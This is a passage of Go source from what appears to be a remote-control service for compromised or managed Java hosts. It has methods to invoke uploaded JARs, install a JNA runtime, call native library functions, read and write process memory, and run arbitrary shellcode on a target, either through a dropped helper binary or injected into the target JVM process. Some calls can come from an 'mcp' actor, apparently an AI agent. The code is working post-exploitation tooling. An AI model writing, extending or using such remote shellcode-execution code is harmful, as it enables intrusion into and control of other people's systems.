	if in.JarID != "" {
		layerArgs["jar_id"] = []byte(strings.TrimSpace(in.JarID))
	}
	if in.Offset > 0 {
		layerArgs["offset"] = []byte(strconv.Itoa(in.Offset))
	}
	if in.Limit > 0 {
		layerArgs["limit"] = []byte(strconv.Itoa(in.Limit))
	}
	if in.Query != "" {
		layerArgs["query"] = []byte(in.Query)
	}
	if in.IncludeResources {
		layerArgs["include_resources"] = []byte("1")
	}
	if in.ClassName != "" {
		layerArgs["class_name"] = []byte(strings.TrimSpace(in.ClassName))
	}
	if in.ResourceName != "" {
		layerArgs["resource_name"] = []byte(strings.TrimSpace(in.ResourceName))
	}
	call, err := s.newRemotePluginClient(ctx, siteID, s.pingTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, "java.code_exec.jar_inspect", siteID, in.JarID, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JAR inspect denied", Params: map[string]any{"action": action, "jar_id": in.JarID}, Result: errorResultDetails(err)})
		return nil, err
	}
	defer call.cancel()
	if !strings.EqualFold(call.site.Runtime, "java") {
		uErr := &javaexec.Error{Code: "unsupported_runtime", Message: fmt.Sprintf("java.jar is only available for java sites (got %q)", call.site.Runtime)}
		s.logActivityWithDetails(ctx, actor, "java.code_exec.jar_inspect", call.site.ID, in.JarID, "deny", uErr.Code, &store.ActivityDetails{Summary: "JAR inspect rejected for non-Java site", Params: map[string]any{"action": action}, Result: errorResultDetails(uErr)})
		return nil, uErr
	}
	trace := newPluginRunTrace()
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(call.ctx, call.site, call.keys, call.sess, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, 15000)
	if err != nil {
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "jar_inspect_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJAR,
		Action:        action,
		Source:        firstNonEmpty(actorSource(actor, "inspect_java_code_exec"), "java_exec"),
		PluginID:      javaexec.JARPluginID,
		LayerID:       javaexec.JARHostLayerID,
		PluginVer:     javaexec.JARPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: firstNonEmpty(in.ClassName, in.ResourceName, in.JarID, action),
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	return env, nil
}

func (s *Service) InvokeJavaJAR(ctx context.Context, actor Actor, siteID string, in JavaJARInvokeInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		action = "invoke"
	}
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultSnippetTimeoutMS
	}
	if timeoutMS > javaexec.MaxSnippetTimeoutMS {
		timeoutMS = javaexec.MaxSnippetTimeoutMS
	}
	actName := "java.code_exec.jar_invoke"
	if actor.Type == "mcp" {
		actName = "mcp.invoke_java_jar"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecManage, nil)
	trace := newPluginRunTrace()
	layerArgs := map[string]any{
		"action":     []byte(action),
		"jar_id":     []byte(strings.TrimSpace(in.JarID)),
		"timeout_ms": []byte(strconv.FormatUint(uint64(timeoutMS), 10)),
	}
	if in.ClassName != "" {
		layerArgs["class_name"] = []byte(strings.TrimSpace(in.ClassName))
	}
	if in.Method != "" {
		layerArgs["method"] = []byte(strings.TrimSpace(in.Method))
	}
	if len(in.InvokeArgs) > 0 {
		layerArgs["invoke_args"] = append([]string(nil), in.InvokeArgs...)
	} else if in.Args != "" {
		layerArgs["args"] = []byte(in.Args)
	}

	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(timeoutMS)*time.Millisecond+8*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.JarID, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JAR invoke denied", Params: map[string]any{"action": action, "jar_id": in.JarID}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	if !strings.EqualFold(call.site.Runtime, "java") {
		uErr := &javaexec.Error{Code: "unsupported_runtime", Message: fmt.Sprintf("java.jar is only available for java sites (got %q)", call.site.Runtime)}
		s.logActivityWithDetails(ctx, actor, actName, call.site.ID, in.JarID, "deny", uErr.Code, &store.ActivityDetails{Summary: "JAR invoke rejected for non-Java site", Params: map[string]any{"action": action}, AuthScope: authScope, Result: errorResultDetails(uErr), HighRisk: true})
		return nil, uErr
	}
	reqSummary := map[string]any{"action": action, "jar_id": in.JarID, "class_name": in.ClassName, "method": in.Method}
	trace.add("dispatch", "info", "Invoking JAR entry", reqSummary)
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(call.ctx, call.site, call.keys, call.sess, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, timeoutMS+4000)
	if err != nil {
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "invocation_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
		trace.add("response", "error", "JAR invocation failed", map[string]any{"error_code": errCode, "error_message": errMsg})
	} else {
		trace.add("response", "success", "JAR invocation completed", map[string]any{"result_type": m["result_type"]})
	}
	target := firstNonEmpty(m["class_name"], in.ClassName, in.JarID)
	if m["method"] != "" {
		target += "#" + m["method"]
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJAR,
		Action:        action,
		Source:        actorSource(actor, "invoke_java_jar"),
		PluginID:      javaexec.JARPluginID,
		LayerID:       javaexec.JARHostLayerID,
		PluginVer:     javaexec.JARPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: target,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		Truncated:     m["truncated"] == "1" || m["stack_truncated"] == "1",
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(call.site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, call.site.ID, target, "allow", firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Invoked JAR " + target, Params: reqSummary, AuthScope: authScope,
		Result: map[string]any{"status": status, "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) UnloadJavaJAR(ctx context.Context, actor Actor, siteID string, in JavaJARUnloadInput) (*JavaExecEnvelope, error) {
	actName := "java.code_exec.jar_unload"
	if actor.Type == "mcp" {
		actName = "mcp.unload_java_jar"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecManage, nil)
	trace := newPluginRunTrace()
	jarID := strings.TrimSpace(in.JarID)
	if jarID == "" {
		return nil, &javaexec.Error{Code: "invalid_argument", Message: "jar_id is required"}
	}
	call, err := s.newRemotePluginClient(ctx, siteID, s.pingTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, jarID, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JAR unload denied", Params: map[string]any{"jar_id": jarID, "force": in.Force}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	if !strings.EqualFold(call.site.Runtime, "java") {
		uErr := &javaexec.Error{Code: "unsupported_runtime", Message: fmt.Sprintf("java.jar is only available for java sites (got %q)", call.site.Runtime)}
		s.logActivityWithDetails(ctx, actor, actName, call.site.ID, jarID, "deny", uErr.Code, &store.ActivityDetails{Summary: "JAR unload rejected for non-Java site", Params: map[string]any{"jar_id": jarID}, AuthScope: authScope, Result: errorResultDetails(uErr), HighRisk: true})
		return nil, uErr
	}
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(call.ctx, call.site, call.keys, call.sess, javaexec.JARHostLayerID, javaexec.JARPluginVer, map[string]any{
		"action": []byte("unload"),
		"jar_id": []byte(jarID),
		"force":  []byte(boolFlag(in.Force)),
	}, 15000)
	if err != nil {
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "unload_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	} else {
		s.forgetLoadedJarBytes(call.site.ID, jarID)
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJAR,
		Action:        "unload",
		Source:        actorSource(actor, "unload_java_jar"),
		PluginID:      javaexec.JARPluginID,
		LayerID:       javaexec.JARHostLayerID,
		PluginVer:     javaexec.JARPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: jarID,
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(call.site.ID, env, map[string]any{"jar_id": jarID, "force": in.Force})
	s.logActivityWithDetails(ctx, actor, actName, call.site.ID, jarID, "allow", firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Unloaded JAR " + jarID, Params: map[string]any{"jar_id": jarID, "force": in.Force}, AuthScope: authScope,
		Result: map[string]any{"status": status, "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

// ==================== Phase 3: java.jna & Tools Bridge Service Methods ====================

func (s *Service) ManageJavaJNATool(ctx context.Context, actor Actor, siteID string, in JavaJNARuntimeInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		action = "status"
	}
	actName := "java.code_exec.jna_runtime"
	if actor.Type == "mcp" {
		actName = "mcp.manage_java_jna_tool"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecManage, nil)
	trace := newPluginRunTrace()
	call, err := s.newRemotePluginClient(ctx, siteID, s.fileTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, action, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JNA runtime action denied", Params: map[string]any{"action": action}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	if !strings.EqualFold(site.Runtime, "java") {
		uErr := &javaexec.Error{Code: "unsupported_runtime", Message: fmt.Sprintf("java.jna is only available for java sites (got %q)", site.Runtime)}
		s.logActivityWithDetails(ctx, actor, actName, site.ID, action, "deny", uErr.Code, &store.ActivityDetails{Summary: "JNA runtime action rejected for non-Java site", Params: map[string]any{"action": action}, AuthScope: authScope, Result: errorResultDetails(uErr), HighRisk: true})
		return nil, uErr
	}
	started := time.Now()
	var resp *session.PluginExecResponse

	if sub, ok := strings.CutPrefix(action, "bridge_"); ok {
		subArgs := map[string]any{}
		if in.ToolID != "" {
			subArgs["tool_id"] = []byte(in.ToolID)
		} else {
			subArgs["tool_id"] = []byte("jna")
		}
		if in.ConsumerID != "" {
			subArgs["consumer_id"] = []byte(in.ConsumerID)
		}
		if in.LeaseID != "" {
			subArgs["lease_id"] = []byte(in.LeaseID)
		}
		if in.ToolAction != "" {
			subArgs["tool_action"] = []byte(in.ToolAction)
		}
		if len(in.CallArgs) > 0 {
			subArgs["call_args"] = toNTLVMap(in.CallArgs)
		}
		resp, err = s.invokeJavaExecHost(reqCtx, site, keys, pc, map[string]any{
			"action":     []byte("tools_bridge"),
			"sub_action": []byte(sub),
			"sub_args":   subArgs,
		}, 15000)
	} else {
		layerArgs := map[string]any{"action": []byte(action)}
		if action == "install" {
			var allowedRoots []string
			if authScope != nil {
				allowedRoots = authScope.AllowedRoots
			}
			if len(allowedRoots) > 0 {
				if stResp, stErr := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, map[string]any{"action": []byte("status")}, 10000); stErr == nil && stResp != nil && stResp.OK {
					sm := ntlvStringMap(stResp.Data)
					if sm["installed"] == "1" {
						if existingDir := firstNonEmpty(sm["extract_dir"], sm["staging_dir"]); existingDir != "" {
							if cerr := fsmanager.CheckAllowedRoots(existingDir, allowedRoots); cerr != nil {
								s.logActivityWithDetails(ctx, actor, actName, site.ID, existingDir, "deny", "path_not_allowed", &store.ActivityDetails{
									Summary:    "Existing JNA installation is outside allowed_roots",
									TargetPath: existingDir,
									Params:     map[string]any{"action": action, "existing_dir": existingDir},
									AuthScope:  authScope,
									Result:     map[string]any{"error_code": "path_not_allowed", "error_message": cerr.Error()},
									HighRisk:   true,
								})
								return nil, &javaexec.Error{Code: "path_not_allowed", Message: cerr.Error()}
							}
						}
					}
				}
			}
			probe, perr := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, in.StagingPath, allowedRoots)
			if perr != nil {
				return nil, perr
			}
			jarBytes, platID, _, jerr := assets.ResolveSlimJNAJar(probe["os_name"], probe["os_arch"])
			if jerr != nil {
				return nil, &javaexec.Error{Code: "unsupported_platform", Message: jerr.Error()}
			}
			trace.add("artifact", "info", "Resolved slimmed JNA JAR for target platform", map[string]any{"platform_id": platID, "size_bytes": len(jarBytes)})
			if len(jarBytes) > javaexec.MaxJARInlineBytes {
				uid, uerr := s.uploadChunkedToHost(reqCtx, site, keys, pc, "jna", jarBytes, 20000)
				if uerr != nil {
					return nil, uerr
				}
				layerArgs["upload_id"] = []byte(uid)
			} else {
				layerArgs["jna_jar_bytes"] = jarBytes
			}
			layerArgs["platform_id"] = []byte(platID)
			if strings.TrimSpace(in.StagingPath) != "" {
				layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
			} else if probe["staging_dir"] != "" {
				layerArgs["staging_dir"] = []byte(probe["staging_dir"])
			}
		} else if action == "uninstall" && in.Force {
			layerArgs["force"] = []byte("1")
		}
		resp, err = s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, layerArgs, 30000)
	}
	if err != nil {
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "jna_runtime_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJNA,
		Action:        action,
		Source:        actorSource(actor, "manage_java_jna_tool"),
		PluginID:      javaexec.JNAPluginID,
		LayerID:       javaexec.JNAAdapterLayerID,
		PluginVer:     javaexec.JNAPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: firstNonEmpty(m["platform_id"], in.LeaseID, action),
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	if action != "status" && action != "bridge_status" && action != "bridge_has" {
		s.persistJavaExecHistory(site.ID, env, map[string]any{"action": action, "force": in.Force, "staging_path": in.StagingPath})
	}
	s.logActivityWithDetails(ctx, actor, actName, site.ID, action, "allow", firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "JNA runtime action " + action, Params: map[string]any{"action": action, "force": in.Force}, AuthScope: authScope,
		Result: map[string]any{"status": status, "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) InvokeJavaJNANative(ctx context.Context, actor Actor, siteID string, in JavaJNANativeInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		return nil, &javaexec.Error{Code: "invalid_argument", Message: "action is required"}
	}
	actName := "java.code_exec.native_library"
	if actor.Type == "mcp" {
		actName = "mcp.invoke_java_native"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeNativeExecute, nil)
	trace := newPluginRunTrace()
	layerArgs := map[string]any{"action": []byte(action)}
	if in.Library != "" {
		layerArgs["library"] = []byte(in.Library)
	}
	if in.LibID != "" {
		layerArgs["lib_id"] = []byte(in.LibID)
	}
	if in.Symbol != "" {
		layerArgs["symbol"] = []byte(in.Symbol)
	}
	if in.CallFlags != 0 {
		layerArgs["call_flags"] = []byte(strconv.Itoa(in.CallFlags))
	}
	if in.FnID != "" {
		layerArgs["fn_id"] = []byte(in.FnID)
	}
	if in.ReturnType != "" {
		layerArgs["return_type"] = []byte(in.ReturnType)
	}
	if in.ReturnLength > 0 {
		layerArgs["return_length"] = []byte(strconv.Itoa(in.ReturnLength))
	}
	if in.CaptureLastError {
		layerArgs["capture_last_error"] = []byte("1")
	}
	if len(in.NativeArgs) > 0 {
		arr := make([]any, len(in.NativeArgs))
		for i, a := range in.NativeArgs {
			arr[i] = map[string]any{
				"type":  []byte(a.Type),
				"value": []byte(fmt.Sprint(a.Value)),
			}
		}
		layerArgs["native_args"] = arr
	}
	if in.Size > 0 {
		layerArgs["size"] = []byte(strconv.FormatInt(in.Size, 10))
	}
	if in.Wide {
		layerArgs["wide"] = []byte("1")
	}
	if in.Value != "" {
		layerArgs["value"] = []byte(in.Value)
	}
	if in.HandleID != "" {
		layerArgs["handle_id"] = []byte(in.HandleID)
	}
	if in.MemID != "" {
		layerArgs["mem_id"] = []byte(in.MemID)
	}
	if in.StrID != "" {
		layerArgs["str_id"] = []byte(in.StrID)
	}
	if in.Address != "" {
		layerArgs["address"] = []byte(in.Address)
	}
	if in.Offset != 0 {
		layerArgs["offset"] = []byte(strconv.FormatInt(in.Offset, 10))
	}
	if in.Length > 0 {
		layerArgs["length"] = []byte(strconv.Itoa(in.Length))
	}
	if in.DataB64 != "" {
		raw, _, err := javaexec.DecodeClassBytes(in.DataB64, "", javaexec.MaxJNASingleAllocBytes)
		if err != nil {
			return nil, err
		}
		layerArgs["data"] = raw
	} else if in.Hex != "" {
		layerArgs["hex"] = []byte(in.Hex)
	}

	call, err := s.newRemotePluginClient(ctx, siteID, s.fileTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, action, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JNA native action denied", Params: map[string]any{"action": action}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	if !strings.EqualFold(call.site.Runtime, "java") {
		uErr := &javaexec.Error{Code: "unsupported_runtime", Message: fmt.Sprintf("java.jna is only available for java sites (got %q)", call.site.Runtime)}
		s.logActivityWithDetails(ctx, actor, actName, call.site.ID, action, "deny", uErr.Code, &store.ActivityDetails{Summary: "JNA native action rejected for non-Java site", Params: map[string]any{"action": action}, AuthScope: authScope, Result: errorResultDetails(uErr), HighRisk: true})
		return nil, uErr
	}
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(call.ctx, call.site, call.keys, call.sess, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, layerArgs, 30000)
	if err != nil {
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "jna_native_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	target := firstNonEmpty(in.Symbol, in.Library, in.FnID, in.LibID, in.MemID, in.StrID, in.HandleID, action)
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJNA,
		Action:        action,
		Source:        actorSource(actor, "invoke_java_native"),
		PluginID:      javaexec.JNAPluginID,
		LayerID:       javaexec.JNAAdapterLayerID,
		PluginVer:     javaexec.JNAPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: target,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	if action != "list_handles" {
		s.persistJavaExecHistory(call.site.ID, env, map[string]any{"action": action, "target": target, "return_type": in.ReturnType})
	}
	s.logActivityWithDetails(ctx, actor, actName, call.site.ID, target, "allow", firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "JNA native " + action + " on " + target, Params: map[string]any{"action": action, "target": target}, AuthScope: authScope,
		Result: map[string]any{"status": status, "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

// ==================== Phase 4: native.loader Service Methods ====================

func (s *Service) ProbeNativeLoader(ctx context.Context, actor Actor, siteID string, in JavaNativeProbeInput) (*JavaExecEnvelope, error) {
	trace := newPluginRunTrace()
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecRead, nil)
	call, err := s.newRemotePluginClient(ctx, siteID, s.fileTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, "java.code_exec.native_probe", siteID, in.StagingPath, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "Native probe denied", Params: map[string]any{"staging_path": in.StagingPath}, AuthScope: authScope, Result: errorResultDetails(err)})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	if !strings.EqualFold(site.Runtime, "java") {
		uErr := &javaexec.Error{Code: "unsupported_runtime", Message: fmt.Sprintf("native.loader is only available for java sites (got %q)", site.Runtime)}
		s.logActivityWithDetails(ctx, actor, "java.code_exec.native_probe", site.ID, in.StagingPath, "deny", uErr.Code, &store.ActivityDetails{Summary: "Native probe rejected for non-Java site", AuthScope: authScope, Result: errorResultDetails(uErr)})
		return nil, uErr
	}
	var allowedRoots []string
	if authScope != nil {
		allowedRoots = authScope.AllowedRoots
	}
	probe, err := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, in.StagingPath, allowedRoots)
	if err != nil {
		return nil, err
	}
	helperBin, platID, helperSHA, herr := assets.ResolveNativeHelperBinary(probe["os_name"], probe["os_arch"], "")
	layerArgs := map[string]any{"action": []byte("native_probe")}
	if strings.TrimSpace(in.StagingPath) != "" {
		layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
	} else if probe["staging_dir"] != "" {
		layerArgs["staging_dir"] = []byte(probe["staging_dir"])
	}
	if in.VerifyHelper && herr == nil {
		layerArgs["verify_helper"] = []byte("1")
		layerArgs["helper_bytes"] = helperBin
		layerArgs["helper_sha256"] = []byte(helperSHA)
	}
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, layerArgs, 20000)
	if err != nil {
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	outData := map[string]any{}
	maps.Copy(outData, resp.Data)
	outData["helper_available"] = herr == nil
	outData["helper_platform_id"] = platID
	outData["helper_sha256_embedded"] = helperSHA
	if herr != nil {
		outData["helper_unavailable_reason"] = herr.Error()
	}
	outData["jna_status"] = probe["jna_status"]
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "native_probe_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelNative,
		Action:        "probe",
		Source:        actorSource(actor, "inspect_java_code_exec"),
		PluginID:      javaexec.NativeLoaderPluginID,
		LayerID:       javaexec.NativeHelperID,
		PluginVer:     javaexec.NativeLoaderVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: platID,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          outData,
		Logs:          trace.logs(),
	}
	return env, nil
}

func (s *Service) ExecuteNativeShellcode(ctx context.Context, actor Actor, siteID string, in JavaNativeShellcodeInput) (*JavaExecEnvelope, error) {
	mode := strings.ToLower(strings.TrimSpace(in.ExecutionMode))
	if mode == "" {
		mode = "helper"
	}
	if mode != "helper" && mode != "in_process" {
		return nil, &javaexec.Error{Code: "invalid_argument", Message: "execution_mode must be 'helper' or 'in_process'"}
	}
	if mode == "in_process" && !in.ConfirmInProcess {
		return nil, &javaexec.Error{Code: "confirmation_required", Message: "in_process shellcode requires confirm_in_process=true (runs inside target JVM process and can crash JVM)"}
	}
	declOS, declArch, declBits := javaexec.NormalizePlatformTriple(in.DeclaredOS, in.DeclaredArch, in.DeclaredBits)
	if declOS == "" || declArch == "" || declBits == "" {
		return nil, &javaexec.Error{Code: "platform_mismatch", Message: "declared_os, declared_arch, and declared_bits are required"}
	}
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultHelperTimeoutMS
	}
	if timeoutMS > javaexec.MaxHelperTimeoutMS {
		timeoutMS = javaexec.MaxHelperTimeoutMS
	}
	var payload []byte
	var err error
	if strings.TrimSpace(in.PayloadPath) == "" {
		payload, _, err = javaexec.DecodeClassBytes(in.PayloadB64, in.PayloadHex, javaexec.MaxNativeInlineBytes)
		if err != nil {
			return nil, err
		}
	}

	actName := "java.code_exec.native_payload"
	if actor.Type == "mcp" {
		actName = "mcp.execute_native_shellcode"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeNativeExecute, nil)
	trace := newPluginRunTrace()
	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(timeoutMS)*time.Millisecond+10*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "Native payload execution denied", Params: map[string]any{"payload_path": in.PayloadPath}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	if !strings.EqualFold(site.Runtime, "java") {
		uErr := &javaexec.Error{Code: "unsupported_runtime", Message: fmt.Sprintf("native.loader is only available for java sites (got %q)", site.Runtime)}
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "deny", uErr.Code, &store.ActivityDetails{Summary: "Native payload execution rejected for non-Java site", AuthScope: authScope, Result: errorResultDetails(uErr), HighRisk: true})
		return nil, uErr
	}
	var allowedRoots []string
	if authScope != nil {
		allowedRoots = authScope.AllowedRoots
	}
	probe, err := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, in.StagingPath, allowedRoots)
	if err != nil {
		return nil, err
	}
	tgtOS, tgtArch, tgtBits := javaexec.NormalizePlatformTriple(probe["os_name"], probe["os_arch"], probe["bits"])
	if tgtOS != declOS || tgtArch != declArch || tgtBits != declBits {
		return nil, &javaexec.Error{
			Code:    "platform_mismatch",
			Message: fmt.Sprintf("declared platform %s/%s/%s does not match target %s/%s/%s", declOS, declArch, declBits, tgtOS, tgtArch, tgtBits),
		}
	}

	started := time.Now()
	var resp *session.PluginExecResponse
	layerID := javaexec.NativeHelperID
	if mode == "in_process" {
		layerID = javaexec.JNAAdapterLayerID
		if len(payload) == 0 {
			return nil, &javaexec.Error{Code: "invalid_argument", Message: "in_process mode requires inline payload_b64 or payload_hex"}
		}
		if probe["jna_status"] != "installed" {
			if _, ierr := s.ManageJavaJNATool(reqCtx, actor, site.ID, JavaJNARuntimeInput{
				Action:      "install",
				StagingPath: firstNonEmpty(strings.TrimSpace(in.StagingPath), probe["staging_dir"]),
			}); ierr != nil {
				return nil, ierr
			}
		}
		resp, err = s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, map[string]any{
			"action":       []byte("exec_in_process_shellcode"),
			"payload":      payload,
			"entry_offset": []byte(strconv.Itoa(in.EntryOffset)),
		}, timeoutMS+4000)
	} else {
		helperBin, _, helperSHA, herr := assets.ResolveNativeHelperBinary(probe["os_name"], probe["os_arch"], "")
		if herr != nil {
			return nil, &javaexec.Error{Code: "helper_not_available", Message: herr.Error()}
		}
		layerArgs := map[string]any{
			"action":        []byte("exec_shellcode"),
			"declared_os":   []byte(declOS),
			"declared_arch": []byte(declArch),
			"declared_bits": []byte(declBits),
			"entry_offset":  []byte(strconv.Itoa(in.EntryOffset)),
			"timeout_ms":    []byte(strconv.FormatUint(uint64(timeoutMS), 10)),
			"helper_bytes":  helperBin,
			"helper_sha256": []byte(helperSHA),
		}
		if strings.TrimSpace(in.StagingPath) != "" {
			layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
		} else if probe["staging_dir"] != "" {
			layerArgs["staging_dir"] = []byte(probe["staging_dir"])
		}
		if strings.TrimSpace(in.PayloadPath) != "" {
			layerArgs["payload_path"] = []byte(strings.TrimSpace(in.PayloadPath))
		} else {
			layerArgs["payload"] = payload
		}
		if in.ArgText != "" {
			layerArgs["arg_text"] = []byte(in.ArgText)
		}
		resp, err = s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, layerArgs, timeoutMS+6000)
	}
	if err != nil {
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
